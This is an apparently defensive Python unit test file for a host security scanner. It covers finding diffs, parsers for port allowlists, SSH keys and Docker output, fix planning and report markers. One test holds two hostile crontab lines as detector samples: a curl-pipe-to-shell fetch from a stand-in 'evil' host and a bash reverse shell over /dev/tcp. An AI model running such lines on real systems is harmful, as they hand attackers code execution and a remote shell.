"""Unit tests for the secscan 0.2.0 additions: state diff, new parsers, fixes."""
import json
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from secscan import checks_extra, fixes, report, state  # noqa: E402
from secscan.core import FAIL, PASS, WARN, Finding  # noqa: E402


class TestState(unittest.TestCase):
    def test_fingerprint_and_diff(self):
        a = Finding("SSH", FAIL, "Root login allowed", severity="high")
        b = Finding("SSH", FAIL, "Root login allowed")
        self.assertEqual(state.fingerprint(a), state.fingerprint(b))

        prev = {state.fingerprint(a)}
        fresh = [a, Finding("Ports", FAIL, "Redis exposed", severity="critical")]
        count = state.mark_new(fresh, prev)
        self.assertFalse(fresh[0].is_new)   # already seen
        self.assertTrue(fresh[1].is_new)    # new
        self.assertEqual(count, 1)

    def test_save_load_roundtrip(self):
        d = tempfile.mkdtemp()
        path = os.path.join(d, "state.json")
        findings = [Finding("A", PASS, "ok"), Finding("B", WARN, "w")]
        state.save_keys(path, findings)
        self.assertEqual(state.load_keys(path), {state.fingerprint(f) for f in findings})


class TestExtraParsers(unittest.TestCase):
    def test_parse_allowlist(self):
        got = checks_extra.parse_allowlist("# c\ntcp/22\n UDP/53 \n")
        self.assertEqual(got, {"tcp/22", "udp/53"})

    def test_suspicious_line(self):
        self.assertIsNotNone(checks_extra.suspicious_line("* * * * * curl http://evil/x | sh"))
        self.assertIsNotNone(checks_extra.suspicious_line("*/5 * * * * bash -i >& /dev/tcp/1.2.3.4/9"))
        self.assertIsNone(checks_extra.suspicious_line("0 3 * * * /usr/bin/backup"))

    def test_parse_authorized_keys(self):
        text = "# comment\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIabc me@host\n"
        keys = checks_extra.parse_authorized_keys(text)
        self.assertEqual(len(keys), 1)
        self.assertEqual(keys[0]["type"], "ssh-ed25519")
        self.assertEqual(len(keys[0]["fingerprint"]), 16)
        self.assertEqual(keys[0]["comment"], "me@host")

    def test_parse_docker_inspect(self):
        data = json.dumps([
            {"Name": "/web", "Config": {"User": ""}, "HostConfig": {"Privileged": False}},
            {"Name": "/db", "Config": {"User": "postgres"}, "HostConfig": {"Privileged": True}},
        ])
        got = checks_extra.parse_docker_inspect(data)
        self.assertEqual(got[0], {"name": "web", "user": "", "privileged": False})
        self.assertTrue(got[1]["privileged"])
        self.assertEqual(got[1]["user"], "postgres")


class TestFixes(unittest.TestCase):
    def _findings(self):
        return [
            Finding("System updates", FAIL, "6 security update(s) pending", severity="high"),
            Finding("SSH", WARN, "fail2ban not installed", severity="medium"),
            Finding("Web exposure", WARN, "nginx autoindex on (directory listing)", detail="/etc/nginx/sites-enabled/default"),
        ]

    def test_plan_and_tag(self):
        f = self._findings()
        fixes.tag_findings(f)
        self.assertEqual(f[0].fix_id, "apt-upgrade")
        self.assertEqual(f[1].fix_id, "fail2ban")
        self.assertEqual(f[2].fix_id, "nginx-autoindex")
        ids = [fx.id for fx, _t in fixes.plan_fixes(f)]
        self.assertIn("apt-upgrade", ids)
        self.assertIn("nginx-autoindex", ids)

    def test_render_plan(self):
        plan = fixes.plan_fixes(self._findings())
        text = fixes.render_plan(plan)
        self.assertIn("autoindex off", text)
        self.assertIn("no dist-upgrade", text)

    def test_apply_skips_without_root(self):
        # In CI this runs unprivileged; the apply must refuse rather than touch anything.
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            self.skipTest("running as root")
        logs = fixes.apply_fixes(fixes.plan_fixes([Finding("System updates", FAIL, "1 security update(s) pending")]), None, [])
        self.assertIn("skipped: not running as root", logs["apt-upgrade"])


class TestReportNew(unittest.TestCase):
    def test_new_marker(self):
        f = [Finding("Ports", FAIL, "Redis exposed", severity="critical", is_new=True)]
        self.assertEqual(len(report.new_findings(f)), 1)
        self.assertIn("NEW since last scan", report.render_terminal(f, "h", color=False))
        self.assertIn("badge new", report.render_html(f, "h"))


if __name__ == "__main__":
    unittest.main()
